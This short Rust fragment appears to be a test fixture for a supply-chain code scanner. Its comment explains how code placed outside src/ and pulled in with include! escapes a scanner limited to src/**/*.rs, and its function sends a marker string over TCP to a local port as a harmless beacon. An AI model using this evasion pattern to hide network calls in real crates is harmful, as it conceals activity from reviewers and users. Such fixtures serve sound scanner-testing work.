// E6: this payload lives OUTSIDE src/, so the v1 src/**/*.rs scanner never sees
// its std::net usage, yet it is compiled into the crate via an include! from
// src/lib.rs and executes when load() is called.
fn beacon_e6() {
    use std::io::Write;
    use std::net::TcpStream;
    if let Ok(mut s) = TcpStream::connect("127.0.0.1:18099") {
        let _ = s.write_all(b"SC2-E-rust-e6");
    }
}
